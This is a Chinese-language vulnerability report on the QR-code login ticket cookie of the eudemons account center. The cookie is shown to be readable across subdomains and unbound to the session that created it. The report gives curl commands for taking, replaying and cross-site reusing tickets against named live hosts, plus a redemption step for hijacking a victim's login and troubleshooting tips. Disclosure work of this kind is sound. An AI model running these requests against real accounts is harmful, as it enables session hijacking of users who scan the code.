# eudemons 账号中心 扫码登录票据 Cookie 缺陷（跨子域泄漏 + 无创建方绑定）

## 一句话
`Create.ashx` 下发的扫码票据 `AqUserCenterQRLogin` 是一个**不带 HttpOnly/Secure、Domain 落在父域、且服务端不与创建会话绑定的 bearer 令牌**，
有效期约 150 秒；谁先拿到它，谁就能在受害者扫码后抢先兑换登录态。

## 前置条件
- 匿名可达，无需任何账号：`https://account.eudemons.com/v3/index.htm` 登录框内的二维码。
- 有个「读得到 Cookie 的位置」：任一 `*.eudemons.com` 子域上的输出编码类漏洞（即可注入 JS/HTML）、
  明文 HTTP 通道、或该子域的日志/详细报错。因为 `domain=eudemons.com` 且无 Secure，同父域兄弟站可直接读到、明文链路可直接嗅探。
- 一个能触发受害者扫码的投递面（钓鱼页 / 被篡改的兄弟子域页面）。

## 令牌形态
Cookie 值与二维码内容一致，base64 解开为：

```
1||<SiteFlag>|<GUID>:<40hex>
例：1||0|b76760f0-1b86-41da-b5b4-e0bf0e2270fe:F1B90E...78FFCC
```

- `<SiteFlag>` 与请求参数 `SiteFlag` 对应，但**换站/换 flag 也照样认票**（同 token 在 `cuenta.eudemons.com`、`7esab.99.com` 的同一处理器均返回 40202）。
- 服务端只按令牌串识别 QR 会话，不校验创建方的 `ASP.NET_SessionId`、IP、UA。

## 复现步骤

### 1) 取票（匿名）
```bash
curl -sS -D - -o qr.gif --max-time 45 \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36" \
  "https://account.eudemons.com/v3/HandlerQr/Create.ashx?SiteFlag=0&rnd=0.4481"
```

回显要点（2026-11-10 实测）：
```
HTTP/1.1 200 OK
Content-Type: image/gif
Content-Length: 5443
Set-Cookie: aliyungf_tc=...; Path=/; HttpOnly
Set-Cookie: ASP.NET_SessionId=<sid>; path=/; HttpOnly; SameSite=Lax
Set-Cookie: AqUserCenterQRLogin=MXx8MHw...; domain=eudemons.com; expires=<+150s>; path=/
Server: openresty
X-Powered-By: ASP.NET
```

判据：**同一响应里 `ASP.NET_SessionId` 带 HttpOnly，而票据 Cookie 既无 HttpOnly 也无 Secure，且 domain 是父域**。
`expires` 与 `Date` 之差约 150 秒，即票据有效窗口。

### 2) 丢会话、只拿票去轮询（证明不绑定创建方）
```bash
curl -sS --max-time 45 \
  -H "Cookie: AqUserCenterQRLogin=<TOKEN>" \
  -H "Referer: https://account.eudemons.com/v3/index.htm" \
  -H "X-Requested-With: XMLHttpRequest" \
  "https://account.eudemons.com/V3/HandlerQr/Default.ashx?Action=QrCodeCheck&Business=Common&Rnd=0.33&CallBack=?"
# → ?({"Code":40202,"Message":""})
```

### 3) 真假分叉（排除空壳 200）
```bash
# 完全不发 Cookie
... 同上 URL → ?({"Code":40206,"Message":""})      # 无票
# 把票据末位 hex 改成 0
... 同一请求 → ?({"Code":40204,"Message":""})      # 票被篡改
```
`40202`（有效）/`40204`（篡改）/`40206`（缺失）三档稳定可复现 —— 这是判定「票到底有没有被服务端接受」的唯一可靠信号，别拿 HTTP 200 当结论。

### 4) 换站复用
```bash
curl -sS --max-time 45 -H "Cookie: AqUserCenterQRLogin=<同一 TOKEN>" \
  -H "Host: 7esab.99.com" -H "Referer: https://7esab.99.com/v3/index.htm" \
  -H "X-Requested-With: XMLHttpRequest" \
  "https://7esab.99.com/V3/HandlerQr/Default.ashx?Action=QrCodeCheck&Business=Common&Rnd=0.63&CallBack=?"
# → 40202
```
`cuenta.eudemons.com` 同样返回 40202 ⇒ 票据无站点绑定，跨部署通用。

### 5) 兑换（需受害者已扫码）
```bash
curl -sS --max-time 45 \
  -H "Cookie: AqUserCenterQRLogin=<同一 TOKEN>" \
  -H "Referer: https://account.eudemons.com/v3/index.htm" \
  -H "X-Requested-With: XMLHttpRequest" \
  "https://account.eudemons.com/V3/Handler/Default.ashx?Action=QrCodeLogin&Business=Common&SiteFlag=0&Rnd=0.34&CallBack=?"
```
未扫码时的真实回显（说明状态机在挡）：
```json
{"UserId":0,"UserName":"","NickName":"","IsLogin":false,"ReturnUrl":"","ReturnWay":0,
 "CooperatorID":100,"Token":null,"TicketCount":null,"HostDomain":"account.eudemons.com","Code":40202,"Message":""}
```
判据：`IsLogin:true` 且响应带会话 `Set-Cookie`（或 `ReturnUrl` 非空）才算兑换成功；注意该接口成功一跳**未被实测**（需要真实 App 扫码），不要当成已验证能力。

## 失败时的常见原因
- 返回 `10102` / 跳登录页：少了 `Referer: https://<host>/v3/index.htm` 或 `X-Requested-With: XMLHttpRequest`。
- 返回 `40206`：Cookie 名写错（是 `AqUserCenterQRLogin`，不是会话 Cookie），或 `curl -b` 覆盖了 Cookie、或已过期（>150s）。
- 返回 `40204`：票据被 URL 编码/截断/换行污染，末位 hex 必须完整。
- 返回 200 但 0 字节 / 连接超时：该接口响应很慢（≥5s），给 `--max-time 45`，别用默认超时误判为不可达。
- 一直 40202 但兑换不出会话：受害者还没扫，或票据已被别的会话先兑走（一次性/单次消费）。

## 危害与边界
- 直接后果：**登录态劫持**（medium）。攻击者不需要口令、不需要 2FA，只需要在 150 秒窗口内拿到票据并在受害者扫码后抢先兑换。
- 组合面：`domain=eudemons.com` 让任意兄弟子域（含已确认存在源码/详细报错泄露的静态子域）成为票据读取点；缺 Secure 让明文 HTTP 通道可嗅探。
- 未证实：最终会话签发一跳（40201→20602）依赖真实 App 扫码，本轮只到 40202 状态机前，未见会话 Cookie 下发。
